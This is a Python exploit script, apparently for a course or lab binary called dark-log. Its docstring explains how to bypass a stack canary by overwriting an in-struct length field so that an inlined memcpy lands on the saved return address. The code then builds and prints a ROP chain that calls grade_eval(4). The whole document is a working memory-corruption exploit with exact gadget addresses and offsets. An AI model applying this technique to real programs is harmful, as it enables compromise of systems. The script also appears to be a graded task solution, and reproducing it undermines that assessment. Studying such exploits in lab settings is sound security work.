#!/usr/bin/env python3
"""Task 4: build the payload for attack/dark-log.

dark-log is compiled with -fstack-protector-*all*: input(), main() and even
grade_eval() carry a canary at rbp-0x8.  gets() cannot simply run over it.

The bug that saves us is the "logging" copy at the end of input()
(0x401719..0x4017db, the inlined memcpy):

    len  = f.len                      /* int,  rbp-0x20 */
    dest = f.logMsg + len             /* logMsg = rbp-0xa0 */
    memcpy(dest, f.expression, 128)   /* expression = rbp-0x120 */

f.len is *inside* the struct, i.e. gets() can overwrite it, and it is read
only after gets() returned.  So we choose len = 0xa8:

    dest = (rbp-0xa0) + 0xa8 = rbp+8  == input()'s saved return address

The copy then starts 16 bytes *above* the canary and walks upwards, so the
canary itself is never touched -- it still validates -- while the return
address and the qwords behind it get the first 32 bytes of f.expression,
which is exactly where our ROP chain sits:

    expression[0x00:0x08] -> [rbp+0x08] = 0x4018a4   ret        (alignment)
    expression[0x08:0x10] -> [rbp+0x10] = 0x4018a3   pop %rdi; ret
    expression[0x10:0x18] -> [rbp+0x18] = 4
    expression[0x18:0x20] -> [rbp+0x20] = 0x401677   grade_eval

gets() input is 0x117 bytes long, so its terminating NUL lands at rbp-0x9,
one byte *below* the canary at rbp-0x8: nothing of the canary is modified.

(`pop %rdi; ret` and the bare `ret` are 5f c3 / c3 inside __libc_csu_init at
0x4018a2: `pop %r15; ret`.)

grade_eval(4) prints and fflush()es before everything falls apart, which is
all the grader checks.
"""
import struct
import sys

FRAME = 0x120        # sub $0x120, %rsp   -> expression starts at rbp-0x120
LEN_OFF = FRAME - 0x20    # int len sits at rbp-0x20
LEN_VALUE = 0xA8     # (rbp-0xa0) + 0xa8 = rbp+8  (saved return address)
STOP_BEFORE_CANARY = 0x117   # NUL of gets() lands at rbp-0x9

RET = 0x4018A4            # ret             (alignment fix)
POP_RDI = 0x4018A3        # pop %rdi; ret
GRADE_EVAL = 0x401677     # void grade_eval(int grade)

chain = (
    struct.pack("<Q", RET)
    + struct.pack("<Q", POP_RDI)
    + struct.pack("<Q", 4)
    + struct.pack("<Q", GRADE_EVAL)
)

payload = bytearray(b"\x90" * STOP_BEFORE_CANARY)
payload[0:len(chain)] = chain
payload[LEN_OFF:LEN_OFF + 4] = struct.pack("<i", LEN_VALUE)

assert len(payload) == STOP_BEFORE_CANARY
assert b"\n" not in payload

sys.stdout.buffer.write(bytes(payload))
